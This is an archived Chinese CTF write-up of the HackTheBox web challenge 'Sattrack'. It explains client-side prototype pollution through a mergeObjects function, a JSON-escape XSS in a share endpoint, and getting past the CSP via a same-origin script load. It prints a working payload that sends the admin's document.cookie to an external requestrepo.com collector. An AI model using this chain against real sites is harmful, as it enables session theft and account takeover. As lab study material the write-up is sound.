---
title: HTB-Sattrack
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/htb-sattrack
published_at: '2025-09-19'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: wp边做边写的，有点乱。。。 题目是黑盒，只能先看看功能了 /login登录，题目给了partner的密码partner@rockyou.xyz:partn3r123 登录进去之后的几个路由几乎都是纯静态 有个share功能，会回显json，例如
  /partner/share?t
license: 版权归原作者所有
content_hash: sha256:04093930c2549fae9f7857dd6799c02e1403c4bdfe6840f8c065b6a7ee7ceced
---

> **原文标题**：HTB-Sattrack
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/htb-sattrack>
> **发布日期**：2025-09-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-09-19*

更新于
*2025-09-
19*

作者
*ENOCH*

*16~21 分钟*
阅读

> wp边做边写的，有点乱。。。

题目是黑盒，只能先看看功能了

`/login`登录，题目给了partner的密码`partner@rockyou.xyz:partn3r123`

登录进去之后的几个路由几乎都是纯静态

有个share功能，会回显json，例如

`/partner/share?type=dashboard&data=%7B"total_satellites"%3A63%2C"active_satellites"%3A14%2C"system_status"%3A"operational"%7D`

回显为`{"dashboard": "{\"total_satellites\":63,\"active_satellites\":14,\"system_status\":\"operational\"}"}`

尝试改变data来xss，可惜有响应头`Content-Type: text/plain`，尝试了半天没能突破

认真看一遍js之后发现了不对劲的东西

在login目录下发现了一个`mergeObjects`函数，这往往意味着要打原型链污染

部分源码如下

```javascript
function mergeObjects(target, source) {
    let depth = 0;
    function merge(target, source) {
        if (depth > 10) return target;
        depth++;
        for (let key in source) {
            if (typeof source[key] === 'object' && source[key] !== null) {
                target[key] = merge(target[key] || {}, source[key]);
            } else {
                target[key] = source[key];
            }
        }
        return target;
    }
    return merge(target, source);
}
async function loadScripts() {
    console.log("Loading scripts");
    const settings = window.settings.JS_FILES ? window.settings : await retrieveSettings();
    try {
        if (settings.JS_FILES) {
            await Promise.all(Object.values(settings.JS_FILES).map(src => {
                return new Promise((resolve, reject) => {
                    const script = document.createElement("script");
                    script.src = src;
                    script.onload = resolve;
                    script.onerror = reject;
                    document.body.appendChild(script);
                });
            }));
        }
    } catch (error) {
        console.error("Failed to load scripts:", error);
    } finally {
        console.log("Scripts loaded");
    }
}
​
async function startApplication() {
    const params = new URLSearchParams(window.location.search);
    const userMessage = params.get('message');
    let isValidated = false;
    let defaultConfig = { text: "" };
    try {
        const userConfig = JSON.parse(decodeURIComponent(userMessage));
​
        let config = mergeObjects(defaultConfig, userConfig);
​
        if (await validateMessage(config)) {
            isValidated = true;
        } else {
            isValidated = false;
        }
    } catch (e) {
        console.error("Error processing message:", e);
    }
​
    await loadScripts();
    if (isValidated) {
        console.log("Validated");
        showError(defaultConfig.text);
    } else if (!isLoaded && userMessage !== null) {
        console.log("Not validated");
        showError("Invalid message!");
    }
}
```

注意到`startApplication`这里会把message参数当json然后merge，这里便存在原型链污染

又注意到`loadScripts`这个函数，或许能通过原型链污染，加载一段js

这时又不得不提到csp了

```
content-security-policy: default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; form-action 'self'; font-src 'self' https://fonts.gstatic.com; connect-src *
```

从这段csp来看，从外部引入js是不可能了，只能从同源端点入手

想了想，或许可以拿之前那个返回json的端点

尝试一下

`/login?message={"__proto__":{"JS_FILES":["/partner/share?type=**/alert(1)//"]}}`

不过因为返回的是json，我们必须逃出json才能注入自己的代码（不然返回的json会被忽略，上面的就报错而且忽略了

发现竟然对`"`和`}`都没有转义

但是因为我们要包裹在message的json里面发送，所以使用unicode编码避免json出问题

`/login?message={"__proto__":{"JS_FILES":["/partner/share?type=\u0022\u007d\u000aalert(1)//\u0022"]}}`

相当于`/partner/share?type="}/nalert(1)//"`这样就能逃逸出json了

成功弹窗之后，修改payload发给管理员

```
http://127.0.0.1/login?message={"__proto__":{"JS_FILES":["/partner/share?type=\u0022\u007d\u000afetch(['http://acsu607e.requestrepo.com/?',document.cookie].join(''))//\u0022"]}}
```

其中为了避免+被解释为空格，选择用join拼接字符串

然后就拿到token了

进入管理员面板找到flag

`HTB{xxxxxx_xxxx_xx_xxx_xxxxxxxxx}`

![](./images/01.webp)

[hackthebox](/categories/hackthebox)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[2月 22, 2026

#### HTB Return

Return 拿shell 先简单nmap看看开放了什么常用端口 # nmap 10.129.242.236
PORT     STATE SERVICE
53/tcp   open domain
80/tcp   open http
88/tcp   open kerberos-sec
13](/archives/htb-return)

[2月 14, 2026

#### HTB Timelapse

先nmap PORT     STATE SERVICE           VERSION
53/tcp   open domain           Simple DNS Plus
88/tcp   open kerberos-sec     Microsoft Windows](/archives/htb-timelapse)

[2月 12, 2026

#### HTB Support

先nmap一下 # nmap -sS -sV -A -Pn 10.129.250.29
<...>
PORT     STATE SERVICE       VERSION
53/tcp   open domain       Simple DNS Plus
88/tcp   open ker](/archives/htb-support)

[下一篇

WMCTF 2025 wp](/archives/wmctf-2025-wp)
[上一篇

N1CTF junior 2025 (2/2)出题小记](/archives/n1ctf-junior-2025)
